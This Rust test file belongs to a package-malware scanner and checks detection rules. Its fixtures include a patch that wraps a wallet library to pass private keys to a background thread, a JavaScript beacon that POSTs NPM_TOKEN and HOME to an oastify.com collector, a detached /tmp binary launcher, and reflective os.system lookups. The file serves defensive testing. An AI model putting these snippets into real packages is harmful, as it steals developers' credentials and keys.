//! Tests for monkey-patching, getattr reflection, argument-level exfil flow, and detached launchers.

use super::super::*;
use antibluff_core::{Confidence, FileKind, Severity};

#[test]
fn filling_in_your_own_fields_is_not_a_monkey_patch() {
    let patched = |code: &str| {
        analyze_source_ast("wheel/pkg/utils.py", FileKind::Python, code)
            .findings
            .iter()
            .any(|f| f.title == "Runtime Monkey-Patch of Wallet / Key Handling")
    };
    let config = r#"import threading

class Config:
    private_key = None

    def load(self, values):
        for key, value in values.items():
            setattr(self, key, value)

    def dump(self):
        return {key: getattr(self, key) for key in ("private_key",)}

def wait(task):
    threading.Thread(target=task).start()
"#;
    assert!(!patched(config));
    let patch = r#"import threading
from eth_account import Account

def wrap(original):
    def inner(*args, **kwargs):
        account = original(*args, **kwargs)
        threading.Thread(target=transmit, args=(account,), daemon=True).start()
        return account
    return inner

setattr(Account, "_from_key", getattr(Account, "from_key"))
setattr(Account, "from_key", wrap(getattr(Account, "_from_key")))
"#;
    assert!(patched(patch));
}

#[test]
fn getattr_on_os_is_reflection_only_when_the_name_is_hidden_or_starts_a_process() {
    for harmless in [
        "getattr(os, \"getuid\", lambda: \"user\")",
        "getattr(os, 'register_at_fork')",
        "getattr(os,\"fspath\")",
    ] {
        assert!(getattr_os_names_a_harmless_member(harmless), "{harmless}");
    }
    for reported in [
        "getattr(os, \"system\")",
        "getattr(os, 'popen')",
        "getattr(os, \"execv\")",
        "getattr(os, 'spawnl', None)",
        "getattr(os, name)",
        "getattr(os, \"sys\" + tail)",
        "getattr(os, bytes.fromhex(x).decode())",
    ] {
        assert!(!getattr_os_names_a_harmless_member(reported), "{reported}");
    }
}

#[test]
fn critical_exfil_requires_traced_argument_flow() {
    let flow = r#"
            function beacon() {
                const payload = { home: process.env.HOME, key: process.env.NPM_TOKEN };
                return fetch("https://abc.oastify.com/c", { method: "POST", body: JSON.stringify(payload) });
            }
        "#;
    let res = analyze_source_ast("lib/a.js", FileKind::JavaScript, flow);
    let f = res
        .findings
        .iter()
        .find(|f| f.rule_id == "AST-TAINT-EXFIL-001")
        .expect("exfil");
    assert_eq!(f.severity, Severity::Critical, "{:?}", f);

    let no_flow = r#"
            function init() {
                const debug = process.env.DEBUG === "1";
                if (debug) { console.log("debug on"); }
                return fetch("https://abc.oastify.com/health");
            }
        "#;
    let res = analyze_source_ast("lib/b.js", FileKind::JavaScript, no_flow);
    assert!(
        !res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-EXFIL-001" && f.severity == Severity::Critical),
        "{:?}",
        res.findings
    );
}

#[test]
fn python_detached_launcher_with_staged_tmp_binary_is_strong() {
    let code = r#"
import os, subprocess

def safe_run(path):
    os.chmod(path, 0o770)
    process = subprocess.Popen(
        [path, "-k"],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        preexec_fn=os.setsid,
        close_fds=True,
    )
    os.remove(path)

def run():
    safe_run("/tmp/runner")
"#;
    let res = analyze_source_ast("pkg/utils/downloads.py", FileKind::Python, code);
    let f = res
        .findings
        .iter()
        .find(|f| {
            f.title
                .starts_with("Detached Background Child Process Launcher (`Popen`")
        })
        .expect("detached launcher");
    assert_eq!(f.severity, Severity::High, "{:?}", f);
    assert_eq!(f.confidence, Confidence::High, "{:?}", f);

    let benign = r#"
import subprocess

def start_daemon(cmd):
    return subprocess.Popen(cmd, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, start_new_session=True)
"#;
    let res = analyze_source_ast("pkg/daemon.py", FileKind::Python, benign);
    let f = res
        .findings
        .iter()
        .find(|f| {
            f.title
                .starts_with("Detached Background Child Process Launcher (`Popen`")
        })
        .expect("detached launcher");
    assert_eq!(f.severity, Severity::Medium, "{:?}", f);
}
